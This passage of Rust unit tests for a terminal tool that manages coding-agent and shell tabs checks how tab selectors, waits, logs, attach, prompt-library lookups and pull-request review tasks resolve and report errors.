        let persisted = |id: &str, cli: &str, run: Option<&str>| crate::PersistedTab { props: Default::default(), marked_unread: false, by_agent: false,
            agent_args: Vec::new(), id: id.into(), cli: cli.into(), title: None, custom_title: false,
            is_default: false, command: None, session_id: None, pane_leaf_id: None,
            run_member: run.map(str::to_string), pinned: false, scheduled: Vec::new(),
        };
        let t = host.tasks.iter_mut().find(|t| t.id == "w3").unwrap();
        t.persisted_tabs = vec![persisted("tab-run", "custom", Some("")), persisted("tab-sh", "shell", None)];
        let t = t.clone();
        let ok = |sel: &str, reach| resolve_tab_selector_with(&host, &t, sel, reach).is_ok();
        assert!(ok("tab-run", TabReach::AgentsOrRunRead));
        assert!(!ok("tab-run", TabReach::AgentsOnly));
        assert!(!ok("tab-sh", TabReach::AgentsOrRunRead));
    }

    #[test]
    fn tab_close_degrades_to_an_exact_persisted_id_and_still_guards() {
        // No snapshot: the same degraded path the selector already has,
        // and the durable record is what answers "is this the default?".
        let host = StubHost::default();
        host.rpc_results
            .lock()
            .unwrap()
            .insert("close_tab".into(), Ok(serde_json::json!({})));
        let persisted = |id: &str, is_default: bool| crate::PersistedTab { props: Default::default(), marked_unread: false, by_agent: false,
            agent_args: Vec::new(),
            id: id.into(),
            cli: "claude".into(),
            title: None,
            custom_title: false,
            is_default,
            command: None,
            session_id: None,
            pane_leaf_id: None,
            run_member: None,
            pinned: false,
            scheduled: Vec::new(),
        };
        let mut host = host;
        host.tasks.iter_mut().find(|t| t.id == "w3").unwrap().persisted_tabs =
            vec![persisted("tab-a", true), persisted("tab-b", false)];

        // The default tab is guarded even with no live snapshot at all.
        let reply = handle(&close_req("tab-a", false), &host);
        assert_eq!(reply.error.expect("refused").code, ErrorCode::Unsupported);
        // A secondary one closes, labelled from the durable record.
        let reply = handle(&close_req("tab-b", false), &host);
        assert!(reply.ok, "{:?}", reply.error);
        match reply.data {
            Some(ReplyData::TabClose(c)) => {
                assert_eq!(c.tab_id, "tab-b");
                assert_eq!(c.title, "claude", "no stored title falls back to the cli id");
                assert!(!c.was_default);
            }
            other => panic!("expected tab_close, got {other:?}"),
        }
    }

    #[test]
    fn selector_resolves_id_index_title_and_cli() {
        let host = StubHost::default();
        seed_strip(&host);
        let t = w3(&host);
        for (sel, want) in [
            ("tab-b", "tab-b"),        // the identity itself
            ("2", "tab-b"),            // 1-based strip index
            ("fixing tests", "tab-b"), // title
            ("CODEX", "tab-b"),        // cli id, case-insensitive
            ("1", "tab-a"),
        ] {
            let got = resolve_tab_selector(&host, &t, sel).unwrap_or_else(|e| {
                panic!("selector {sel:?} should resolve: {}", e.message)
            });
            assert_eq!(got.id, want, "selector {sel:?}");
        }
    }

    #[test]
    fn selector_ambiguity_is_an_error_listing_candidates_never_a_guess() {
        let host = StubHost::default();
        push_tabs(
            &host,
            "w3",
            "idle",
            vec![
                tab_state("tab-a", "agent", "claude", "claude", Some("idle"), true, true),
                tab_state("tab-b", "agent", "claude", "claude", Some("idle"), true, false),
            ],
        );
        let e = resolve_tab_selector(&host, &w3(&host), "claude").unwrap_err();
        assert_eq!(e.code, ErrorCode::Ambiguous);
        for needle in ["tab-a", "tab-b", "[1]", "[2]"] {
            assert!(e.message.contains(needle), "{}", e.message);
        }
    }

    #[test]
    fn a_tab_id_the_snapshot_has_not_caught_up_with_still_resolves() {
        // `termic tab` prints an id the moment the tab exists on disk, but the
        // webview's per-tab snapshot is only whatever it last reported. A
        // script doing `id=$(termic tab ...); termic logs --tab "$id"` used to
        // get "no tab matches" for a tab the CLI had just handed it, because
        // the snapshot was fresh by AGE while missing the new tab entirely.
        let host = StubHost::default();
        let mut t = w3(&host);
        t.persisted_tabs.push(crate::PersistedTab { props: Default::default(), marked_unread: false, by_agent: false,
            agent_args: Vec::new(),
            id: "brand-new".into(),
            cli: "shell".into(),
            title: None,
            custom_title: false,
            is_default: false,
            command: None,
            session_id: None,
            pane_leaf_id: None,
            run_member: None,
            pinned: false,
            scheduled: Vec::new(),
        });
        // Exact id resolves off the durable record...
        let e = resolve_tab_selector(&host, &t, "brand-new").unwrap_err();
        assert_eq!(e.code, ErrorCode::Unsupported, "a shell tab is reachable-but-write-only, not missing");
        // ...while anything that is not an exact id still needs the live
        // strip, and says which of the two it is missing rather than
        // pretending the tab does not exist.
        let miss = resolve_tab_selector(&host, &t, "no-such-tab").unwrap_err();
        assert_eq!(miss.code, ErrorCode::Internal);
        assert!(miss.message.contains("has not reported"));
    }

    #[test]
    fn selector_not_found_names_the_strip() {
        let host = StubHost::default();
        seed_strip(&host);
        let t = w3(&host);
        let e = resolve_tab_selector(&host, &t, "9").unwrap_err();
        assert_eq!(e.code, ErrorCode::NotFound);
        assert!(e.message.contains("has 3 tabs"), "{}", e.message);
        let e = resolve_tab_selector(&host, &t, "0").unwrap_err();
        assert_eq!(e.code, ErrorCode::NotFound);
        let e = resolve_tab_selector(&host, &t, "nope").unwrap_err();
        assert_eq!(e.code, ErrorCode::NotFound);
        // The listing is how a caller learns the strip without a second
        // command.
        assert!(e.message.contains("[1] claude"), "{}", e.message);
        assert!(e.message.contains("[2] fixing tests"), "{}", e.message);
    }

    #[test]
    fn selector_refuses_non_agent_tabs() {
        let host = StubHost::default();
        seed_strip(&host);
        let t = w3(&host);
        for sel in ["3", "Terminal", "tab-c"] {
            let e = resolve_tab_selector(&host, &t, sel).unwrap_err();
            assert_eq!(e.code, ErrorCode::Unsupported, "{sel}");
            assert!(e.message.contains("write-only"), "{}", e.message);
        }
    }

    #[test]
    fn selector_degrades_to_exact_persisted_ids_without_a_snapshot() {
        // No push at all: a recorded id still resolves (scripts that
        // saved what `termic tab` printed), index and title honestly
        // cannot, and a persisted custom tab is refused.
        let host = StubHost::default();
        let mut t = w3(&host);
        t.persisted_tabs = vec![
            crate::PersistedTab { props: Default::default(), marked_unread: false, by_agent: false,
                agent_args: Vec::new(),
                id: "tab-a".into(),
                cli: "claude".into(),
                title: None,
                custom_title: false,
                is_default: true,
                command: None,
                session_id: None,
                pane_leaf_id: None,
                run_member: None,
                pinned: false,
                scheduled: Vec::new(),
            },
            crate::PersistedTab { props: Default::default(), marked_unread: false, by_agent: false,
                agent_args: Vec::new(),
                id: "tab-x".into(),
                cli: "custom".into(),
                title: None,
                custom_title: false,
                is_default: false,
                command: Some("npm run dev".into()),
                session_id: None,
                pane_leaf_id: None,
                run_member: None,
                pinned: false,
                scheduled: Vec::new(),
            },
            crate::PersistedTab { props: Default::default(), marked_unread: false, by_agent: false,
                agent_args: Vec::new(),
                id: "tab-sh".into(),
                cli: "shell".into(),
                title: None,
                custom_title: false,
                is_default: false,
                command: None,
                session_id: None,
                pane_leaf_id: None,
                run_member: None,
                pinned: false,
                scheduled: Vec::new(),
            },
        ];
        assert_eq!(resolve_tab_selector(&host, &t, "tab-a").unwrap().id, "tab-a");
        let e = resolve_tab_selector(&host, &t, "1").unwrap_err();
        assert_eq!(e.code, ErrorCode::Internal);
        assert!(e.message.contains("not reported"), "{}", e.message);
        // Non-agent persisted tabs get the typed write-only refusal, not
        // a resolution that fails later with a misleading message.
        for sel in ["tab-x", "tab-sh"] {
            let e = resolve_tab_selector(&host, &t, sel).unwrap_err();
            assert_eq!(e.code, ErrorCode::Unsupported, "{sel}");
            assert!(e.message.contains("write-only"), "{sel}: {}", e.message);
        }
    }

    #[test]
    fn split_pane_tabs_resolve_by_exact_id_only_and_keep_strip_indices_intact() {
        let host = StubHost::default();
        push_tabs_and_panes(
            &host,
            "w3",
            "working",
            vec![
                tab_state("tab-a", "agent", "claude", "claude", Some("working"), true, true),
                tab_state("tab-b", "agent", "codex", "strip codex", Some("idle"), true, false),
            ],
            vec![
                tab_state("pane-agent", "agent", "codex", "codex", Some("done"), true, false),
                tab_state("pane-sh", "shell", "shell", "Terminal", None, true, false),
            ],
        );
        let t = w3(&host);

        // Exact id finds the split-pane agent tab without changing strip_len.
        let rt = resolve_tab_selector(&host, &t, "pane-agent").unwrap();
        assert_eq!(rt.id, "pane-agent");
        assert_eq!(rt.strip_len, 2);

        // Non-agent split-pane tabs are refused cleanly (not misnumbered "[0]").
        let e = resolve_tab_selector(&host, &t, "pane-sh").unwrap_err();
        assert_eq!(e.code, ErrorCode::Unsupported);
        assert!(e.message.contains("pane tab"), "{}", e.message);

        // Strip index and cli/title lookups stay scoped to top-bar strip_tabs only.
        assert_eq!(resolve_tab_selector(&host, &t, "3").unwrap_err().code, ErrorCode::NotFound);
        assert_eq!(resolve_tab_selector(&host, &t, "codex").unwrap().id, "tab-b");
        assert_eq!(
            cached_tab_states(&host.agent_cache().snapshot(), "w3").unwrap().len(),
            2
        );

        // AnyStripTab (close/rename) refuses pane tabs; AnyTab (prop) reaches both.
        let e = resolve_tab_selector_with(&host, &t, "pane-agent", TabReach::AnyStripTab).unwrap_err();
        assert_eq!(e.code, ErrorCode::Unsupported);
        assert!(e.message.contains("split pane"), "{}", e.message);
        assert_eq!(
            resolve_tab_selector_with(&host, &t, "pane-agent", TabReach::AnyTab).unwrap().id,
            "pane-agent"
        );
        assert_eq!(
            resolve_tab_selector_with(&host, &t, "pane-sh", TabReach::AnyTab).unwrap().id,
            "pane-sh"
        );

        // `wait --tab pane-agent` watches the split-pane tab even while strip tab-a works.
        let reply = handle(
            &req(
                Command::Wait {
                    task: Some("solo".into()),
                    project: None,
                    timeout_ms: Some(100),
                    tab: Some("pane-agent".into()),
                    cwd: None,
                },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait: {reply:?}") };
        assert_eq!(w.result.outcome, WaitOutcome::Done);
    }

    #[test]
    fn send_tab_resolves_then_passes_the_tab_id_to_the_webview() {
        let host = StubHost::default();
        seed_strip(&host);
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true })),
        );
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { tab, .. } = &mut cmd {
            *tab = Some("2".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "send_prompt").unwrap();
        // The webview receives the RESOLVED ID, never the raw selector:
        // one resolver decides what "2" means for every verb.
        assert_eq!(params["tabId"], "tab-b");
        assert!(params.get("spawnPending").map_or(true, |v| v.is_null() || v == false));
    }

    #[test]
    fn send_tab_flag_conflicts_and_bad_selectors_never_reach_the_webview() {
        let host = StubHost::default();
        seed_strip(&host);
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { tab, resume, .. } = &mut cmd {
            *tab = Some("2".into());
            *resume = true;
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        let mut cmd = send_cmd("solo", false);
        if let Command::Send { tab, .. } = &mut cmd {
            *tab = Some("9".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn send_tab_wait_ignores_the_targets_stale_done() {
        // Per-tab state removes SIBLING pollution, but the target's own
        // stale done is still poison: the cache trails the store by the
        // push debounce, and the tab you target is often exactly the one
        // wearing a done badge from its LAST turn. Trusting it settles
        // the wait the instant delivery confirms: a false exit 0 before
        // the new turn even starts. This is the send_wait_ignores_a_
        // stale_sibling_done contract, targeted edition; it pins
        // trust_done=false for send --tab (flipping it greens nothing
        // else and fails only here).
        let host = StubHost::default();
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "delivered", "capable": true })),
        );
        let stale = |state: &str| {
            vec![tab_state("tab-b", "agent", "codex", "codex", Some(state), true, false)]
        };
        push_tabs(&host, "w3", "done", stale("done"));
        let mut cmd = send_cmd("solo", true);
        if let Command::Send { tab, .. } = &mut cmd {
            *tab = Some("tab-b".into());
        }
        let request = req(cmd, Some("tok"));
        std::thread::scope(|scope| {
            let t = scope.spawn(|| handle(&request, &host));
            let prompt_id = loop {
                if let Some((_, params)) =
                    host.rpc_calls.lock().unwrap().iter().find(|(m, _)| m == "send_prompt")
                {
                    break params["promptId"].as_str().unwrap().to_string();
                }
                std::thread::sleep(Duration::from_millis(5));
            };
            host.reports.resolve(&prompt_id, Ok(()));
            // Well inside the idle grace (200ms under cfg(test)): the
            // target's stale done must NOT have settled the wait.
            std::thread::sleep(Duration::from_millis(100));
            assert!(!t.is_finished(), "the target's stale done settled the wait");
            // The real turn: working, then done, on the target tab.
            push_tabs(&host, "w3", "working", stale("working"));
            std::thread::sleep(Duration::from_millis(30));
            push_tabs(&host, "w3", "done", stale("done"));
            let reply = t.join().unwrap();
            let Some(ReplyData::Send(s)) = reply.data else { panic!("expected send, got {reply:?}") };
            assert_eq!(s.wait.expect("wait result").outcome, WaitOutcome::Done);
        });
    }

    #[test]
    fn wait_tab_reads_only_that_tabs_state() {
        // The whole point of --tab: a busy SIBLING must not stall the
        // wait. Aggregate says working; the watched tab is done.
        let host = StubHost::default();
        push_tabs(
            &host,
            "w3",
            "working",
            vec![
                tab_state("tab-a", "agent", "claude", "claude", Some("working"), true, true),
                tab_state("tab-b", "agent", "codex", "codex", Some("done"), true, false),
            ],
        );
        let mut cmd = wait_cmd("solo", Some(2_000));
        if let Command::Wait { tab, .. } = &mut cmd {
            *tab = Some("tab-b".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        let Some(ReplyData::Wait(w)) = reply.data else { panic!("expected wait, got {reply:?}") };
        assert_eq!(w.result.outcome, WaitOutcome::Done);
        assert_eq!(w.result.state.as_deref(), Some("done"));
    }

    #[test]
    fn wait_tab_refuses_dead_and_incapable_tabs_on_first_sight() {
        let host = StubHost::default();
        push_tabs(
            &host,
            "w3",
            "idle",
            vec![
                tab_state("tab-dead", "agent", "claude", "claude", Some("idle"), false, false),
                {
                    let mut t =
                        tab_state("tab-nod", "agent", "nodone", "nodone", None, true, false);
                    t.capable = false;
                    t
                },
            ],
        );
        for (sel, needle) in [
            ("tab-dead", "no agent is running in that tab"),
            ("tab-nod", "work-done detection disabled"),
        ] {
            let mut cmd = wait_cmd("solo", Some(2_000));
            if let Command::Wait { tab, .. } = &mut cmd {
                *tab = Some(sel.into());
            }
            let err = handle(&req(cmd, Some("tok")), &host).error.unwrap();
            assert_eq!(err.code, ErrorCode::Unsupported, "{sel}");
            assert!(err.message.contains(needle), "{sel}: {}", err.message);
        }
    }

    #[test]
    fn wait_tab_errors_when_the_tab_closes_mid_wait() {
        let host = StubHost::default();
        push_tabs(
            &host,
            "w3",
            "working",
            vec![tab_state("tab-a", "agent", "claude", "claude", Some("working"), true, true)],
        );
        let mut cmd = wait_cmd("solo", Some(5_000));
        if let Command::Wait { tab, .. } = &mut cmd {
            *tab = Some("tab-a".into());
        }
        let request = req(cmd, Some("tok"));
        std::thread::scope(|scope| {
            scope.spawn(|| {
                std::thread::sleep(Duration::from_millis(60));
                // The tab vanishes from the strip (closed); the task
                // entry itself stays.
                push_tabs(&host, "w3", "idle", vec![]);
            });
            let err = handle(&request, &host).error.expect("tab-gone error");
            assert_eq!(err.code, ErrorCode::Unsupported);
            assert!(err.message.contains("went away"), "{}", err.message);
        });
    }

    #[test]
    fn logs_tab_reads_that_tabs_ring_and_conflicts_with_shell() {
        let host = StubHost::default();
        seed_strip(&host);
        host.tab_ptys
            .lock()
            .unwrap()
            .insert(("w3".into(), "tab-b".into()), "pty-b".into());
        host.pty_rings
            .lock()
            .unwrap()
            .insert("pty-b".into(), (b"codex says hi".to_vec(), false));
        let logs = |shell: bool, tab: Option<&str>| {
            handle(
                &req(
                    Command::Logs {
                        task: Some("solo".into()),
                        project: None,
                        shell,
                        tab: tab.map(str::to_string),
                        last_bytes: None,
                        cwd: None,
                    },
                    Some("tok"),
                ),
                &host,
            )
        };
        let Some(ReplyData::Logs(l)) = logs(false, Some("2")).data else {
            panic!("expected logs")
        };
        assert_eq!(l.data, "codex says hi");
        assert_eq!(l.source, "agent");
        // --shell + --tab cannot both target something.
        let err = logs(true, Some("2")).error.unwrap();
        assert_eq!(err.code, ErrorCode::BadRequest);
        // A dead agent tab resolves but has no PTY behind it.
        let err = logs(false, Some("1")).error.unwrap();
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("that tab"), "{}", err.message);
    }

    #[test]
    fn attach_tab_resolves_that_tabs_pty() {
        let host = StubHost::default();
        seed_strip(&host);
        host.tab_ptys
            .lock()
            .unwrap()
            .insert(("w3".into(), "tab-b".into()), "pty-b".into());
        host.pty_rings.lock().unwrap().insert("pty-b".into(), (b"backlog".to_vec(), false));
        let attach = |shell: bool, tab: Option<&str>| {
            validate_attach(
                &req(
                    Command::Attach {
                        task: Some("solo".into()),
                        project: None,
                        shell,
                        tab: tab.map(str::to_string),
                        cwd: None,
                    },
                    Some("tok"),
                ),
                &host,
            )
        };
        let Ok((task_id, attachment)) = attach(false, Some("fixing tests")) else {
            panic!("attach with a --tab selector should resolve")
        };
        assert_eq!(task_id, "w3");
        assert_eq!(attachment.pty_id, "pty-b");
        let Err(reply) = attach(true, Some("2")) else {
            panic!("--shell with --tab must be refused")
        };
        assert_eq!(reply.error.unwrap().code, ErrorCode::BadRequest);
    }

    #[test]
    fn status_lists_the_strip_and_degrades_to_unknown() {
        let host = StubHost::default();
        seed_strip(&host);
        let reply = handle(
            &req(
                Command::Status { task: Some("solo".into()), project: None, cwd: None },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::Status(s)) = reply.data else { panic!("expected status") };
        let tabs = s.task.tabs.expect("tabs listed");
        assert_eq!(tabs.len(), 3);
        assert_eq!(
            tabs.iter().map(|t| t.index).collect::<Vec<_>>(),
            vec![1, 2, 3],
            "indices are the --tab <n> contract"
        );
        assert_eq!(tabs[1].id, "tab-b");
        assert_eq!(tabs[1].title, "fixing tests");
        assert_eq!(tabs[2].kind, "shell");
        assert!(tabs[0].is_default);

        // No push: UNKNOWN, not an empty strip.
        let silent = StubHost::default();
        let reply = handle(
            &req(
                Command::Status { task: Some("solo".into()), project: None, cwd: None },
                Some("tok"),
            ),
            &silent,
        );
        let Some(ReplyData::Status(s)) = reply.data else { panic!("expected status") };
        assert!(s.task.tabs.is_none(), "a silent webview must not read as zero tabs");
    }

    #[test]
    fn tab_prompt_rides_the_send_route_targeted_at_the_new_tab() {
        let host = StubHost::default();
        host.script_rpc(
            "new_tab",
            Ok(serde_json::json!({ "tabId": "tab-new", "cli": "claude", "title": "claude" })),
        );
        host.script_rpc(
            "send_prompt",
            Ok(serde_json::json!({ "mode": "spawned", "capable": true })),
        );
        let cmd = Command::Tab {
            agent_args: Vec::new(),
            task: Some("solo".into()),
            project: None,
            kind: proto::TabKind::Agent { id: "claude".into() },
            prompt: Some("run the tests".into()),
            prompt_ref: None,
            wait: false,
            timeout_ms: None,
            resume: None,
            title: None,
            cwd: None,
        };
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Tab(t)) = reply.data else { panic!("expected tab") };
        assert_eq!(t.tab_id, "tab-new");
        let p = t.prompt.expect("prompt outcome");
        assert_eq!(p.mode, proto::send_mode::SPAWNED);
        assert!(p.wait.is_none());
        // One recipe: new_tab, then send_prompt AT the id it returned,
        // spawn-pending so the racing PTY is waited for, not refused.
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(
            calls.iter().map(|(m, _)| m.as_str()).collect::<Vec<_>>(),
            vec!["new_tab", "send_prompt"]
        );
        let (_, params) = &calls[1];
        assert_eq!(params["tabId"], "tab-new");
        assert_eq!(params["spawnPending"], true);
        assert!(params["promptId"].as_str().is_some_and(|p| !p.is_empty()));
    }

    #[test]
    fn tab_prompt_guards_fire_before_any_rpc() {
        let host = StubHost::default();
        let tab = |kind, prompt: Option<&str>, wait| Command::Tab {
            agent_args: Vec::new(),
            task: Some("solo".into()),
            project: None,
            kind,
            prompt: prompt.map(str::to_string),
            prompt_ref: None,
            wait,
            timeout_ms: None,
            resume: None,
            title: None,
            cwd: None,
        };
        for cmd in [
            tab(proto::TabKind::Shell, Some("hi"), false),
            tab(proto::TabKind::Terminal { id: "term-1".into() }, Some("hi"), false),
            tab(proto::TabKind::Agent { id: "claude".into() }, Some("   "), false),
            tab(proto::TabKind::Agent { id: "claude".into() }, None, true),
        ] {
            let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
            assert_eq!(err.code, ErrorCode::BadRequest);
        }
        // A shell task's DEFAULT tab is provably not an agent.
        let mut shell_host = StubHost::default();
        shell_host.tasks.iter_mut().find(|t| t.id == "w3").unwrap().cli = "shell".into();
        let err = handle(
            &req(tab(proto::TabKind::Default, Some("hi"), false), Some("tok")),
            &shell_host,
        )
        .error
        .expect("refused");
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(err.message.contains("--agent"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
        assert!(shell_host.rpc_calls.lock().unwrap().is_empty());
    }

    // ── tab --resume: attach an external session to a NEW tab (GH #169) ──

    #[test]
    fn tab_resume_rides_the_new_tab_rpc() {
        let host = StubHost::default();
        host.script_rpc(
            "new_tab",
            Ok(serde_json::json!({ "tabId": "tab-new", "cli": "claude", "title": "claude" })),
        );
        let mut cmd = tab_cmd("solo", proto::TabKind::Agent { id: "claude".into() });
        if let Command::Tab { resume, .. } = &mut cmd {
            *resume = Some("SESSION-X".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (method, params) = &calls[0];
        assert_eq!(method, "new_tab");
        // One RPC carries the seed: a set-after-create would race the
        // tab's own PTY spawn and resume nothing.
        assert_eq!(params["resume"], "SESSION-X");
    }

    #[test]
    fn tab_resume_guards_fire_before_any_rpc() {
        let host = StubHost::default();
        // A session id on a kind that can never resume one.
        for kind in [proto::TabKind::Shell, proto::TabKind::Default] {
            let mut cmd = tab_cmd("solo", kind);
            if let Command::Tab { resume, .. } = &mut cmd {
                *resume = Some("SESSION-X".into());
            }
            let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
            assert_eq!(err.code, ErrorCode::BadRequest);
            assert!(err.message.contains("--agent"), "{}", err.message);
        }
        // A cwd-resume-only agent: refuse, naming the capable ids.
        let mut cmd = tab_cmd("solo", proto::TabKind::Agent { id: "codex".into() });
        if let Command::Tab { resume, .. } = &mut cmd {
            *resume = Some("SESSION-X".into());
        }
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("refused");
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("claude"), "{}", err.message);
        assert!(host.rpc_calls.lock().unwrap().is_empty());
    }

    #[test]
    fn tab_prompt_failure_still_names_the_opened_tab() {
        let host = StubHost::default();
        host.script_rpc(
            "new_tab",
            Ok(serde_json::json!({ "tabId": "tab-new", "cli": "claude", "title": "claude" })),
        );
        host.script_rpc("send_prompt", Err("cli_send:not_capable: no settle signal".into()));
        let cmd = Command::Tab {
            agent_args: Vec::new(),
            task: Some("solo".into()),
            project: None,
            kind: proto::TabKind::Agent { id: "claude".into() },
            prompt: Some("run".into()),
            prompt_ref: None,
            wait: false,
            timeout_ms: None,
            resume: None,
            title: None,
            cwd: None,
        };
        let err = handle(&req(cmd, Some("tok")), &host).error.expect("error");
        assert_eq!(err.code, ErrorCode::Unsupported);
        assert!(err.message.contains("tab-new"), "{}", err.message);
        assert!(err.message.contains("was opened"), "{}", err.message);
    }

    // ── prompt library (Phase 4) ─────────────────────────────────────

    /// A scripted `list_prompts` reply: the shapes the resolver has to
    /// disambiguate (id vs title, case, disabled, duplicate titles,
    /// empty body).
    fn prompt_lib() -> serde_json::Value {
        serde_json::json!({ "prompts": [
            { "id": "builtin:review", "title": "Review", "body": "Review the diff.",
              "builtin": true, "enabled": true, "modified": false },
            { "id": "builtin:commit", "title": "Commit", "body": "Commit the work.\n",
              "builtin": true, "enabled": false, "modified": true },
            { "id": "cst-1", "title": "review", "body": "Custom review body.",
              "builtin": false, "enabled": true, "modified": false },
            { "id": "cst-2", "title": "Ship it", "body": "a",
              "builtin": false, "enabled": true, "modified": false },
            { "id": "cst-3", "title": "ship IT", "body": "b",
              "builtin": false, "enabled": true, "modified": false },
            { "id": "cst-4", "title": "Empty", "body": "   ",
              "builtin": false, "enabled": true, "modified": false },
        ]})
    }

    #[test]
    fn prompts_lists_the_library_without_bodies() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let reply = handle(&req(Command::Prompts { selector: None }, Some("tok")), &host);
        let Some(ReplyData::Prompts(p)) = reply.data else { panic!("expected prompts, got {reply:?}") };
        assert_eq!(p.prompts.len(), 6);
        assert_eq!(p.prompts[0].id, "builtin:review");
        assert!(p.prompts[0].builtin && p.prompts[0].enabled && !p.prompts[0].modified);
        // Disabled prompts are LISTED (fireable by explicit selector);
        // the flag is what changes, not the row's existence.
        assert!(!p.prompts[1].enabled && p.prompts[1].modified);
        // The list carries no bodies; `show` is the body surface. The
        // fetch itself skips them too (the ~16 KB of builtin bodies
        // never cross the IPC just to be dropped).
        assert!(p.prompts.iter().all(|e| e.body.is_none()));
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls[0].1["bodies"], false, "the list path must not fetch bodies");
    }

    #[test]
    fn prompts_show_resolves_id_first_then_title() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let show = |sel: &str| {
            handle(&req(Command::Prompts { selector: Some(sel.into()) }, Some("tok")), &host)
        };
        // Exact id wins even though a custom prompt is TITLED "review"
        // (the identity philosophy: id is the identity, title a
        // convenience).
        let Some(ReplyData::Prompts(p)) = show("builtin:review").data else { panic!("no data") };
        assert_eq!(p.prompts.len(), 1);
        assert_eq!(p.prompts[0].id, "builtin:review");
        assert_eq!(p.prompts[0].body.as_deref(), Some("Review the diff."));
        // Stray whitespace from shell quoting / copy-paste must not turn
        // an existing prompt into a NotFound: selectors match trimmed.
        let Some(ReplyData::Prompts(p)) = show(" builtin:review ").data else { panic!("no data") };
        assert_eq!(p.prompts[0].id, "builtin:review");
        // Case-insensitive exact title; a DISABLED prompt still resolves
        // (disabled = hidden from the dropdown, not dead).
        let Some(ReplyData::Prompts(p)) = show("commit").data else { panic!("no data") };
        assert_eq!(p.prompts[0].id, "builtin:commit");
        assert!(!p.prompts[0].enabled);
    }

    #[test]
    fn prompts_selector_ambiguity_and_miss_are_typed() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(prompt_lib()));
        let show = |sel: &str| {
            handle(&req(Command::Prompts { selector: Some(sel.into()) }, Some("tok")), &host)
                .error
                .expect("refused")
        };
        // Two prompts titled "Ship it"/"ship IT": ambiguous, candidates
        // listed WITH ids (the fix is to pin the id).
        let err = show("ship it");
        assert_eq!(err.code, ErrorCode::Ambiguous);
        assert!(err.message.contains("cst-2") && err.message.contains("cst-3"), "{}", err.message);
        // "review" title-matches both the builtin and the custom prompt.
        assert_eq!(show("Review").code, ErrorCode::Ambiguous);
        // A miss points at the discovery verb.
        let err = show("nope");
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(err.message.contains("termic prompts"), "{}", err.message);
    }

    // ── review (v21: `new` with a pr) ────────────────────────────────

    fn review_cmd(pr: u64) -> Command {
        let mut cmd = new_cmd("", Some("web"));
        if let Command::New { pr: p, mode, .. } = &mut cmd {
            *p = Some(pr);
            *mode = Some("worktree".into());
        }
        cmd
    }

    /// A library where the tag decides: a disabled tagged prompt and an
    /// empty tagged one come first and must both be passed over.
    fn review_lib() -> serde_json::Value {
        serde_json::json!({ "prompts": [
            { "id": "builtin:commit", "title": "Commit", "body": "Commit.", "builtin": true,
              "enabled": false, "modified": false, "review": true },
            { "id": "cst-4", "title": "Empty", "body": "  ", "builtin": false,
              "enabled": true, "modified": false, "review": true },
            { "id": "builtin:review", "title": "Review", "body": "Review the diff.", "builtin": true,
              "enabled": true, "modified": false },
            { "id": "cst-9", "title": "Deep review", "body": "Run the deep-review skill.", "builtin": false,
              "enabled": true, "modified": false, "review": true },
        ]})
    }

    #[test]
    fn review_names_the_task_after_the_pr_and_takes_the_first_tagged_prompt() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(review_lib()));
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let reply = handle(&req(review_cmd(77), Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "new_task").expect("new_task called");
        assert_eq!(params["name"], "review-pr-77");
        assert_eq!(params["pr"], 77);
        assert_eq!(params["mode"], "worktree");
        // Disabled and empty tagged prompts are skipped; the untagged
        // builtin is not a review prompt however it is titled.
        assert_eq!(params["prompt"], "Run the deep-review skill.");
        assert!(params["promptId"].is_string(), "a review always carries a prompt");
    }

    /// Termic Remote asks for the dialog's naming: no review-pr-<n> default,
    /// the webview names it after the PR's branch. The picked prompt and
    /// the phone's extra text still compose into one prompt.
    #[test]
    fn review_with_name_from_branch_leaves_the_name_to_the_webview() {
        let host = StubHost::default();
        host.script_rpc("list_prompts", Ok(review_lib()));
        host.script_rpc("new_task", Ok(serde_json::json!({ "taskId": "nw1", "spawned": true })));
        let mut cmd = review_cmd(42);
        if let Command::New { name_from_branch, prompt, .. } = &mut cmd {
            *name_from_branch = true;
            *prompt = Some("If nothing is blocking, approve it.".into());
        }
        let reply = handle(&req(cmd, Some("tok")), &host);
        assert!(reply.ok, "{reply:?}");
        let calls = host.rpc_calls.lock().unwrap();
        let (_, params) = calls.iter().find(|(m, _)| m == "new_task").expect("new_task called");
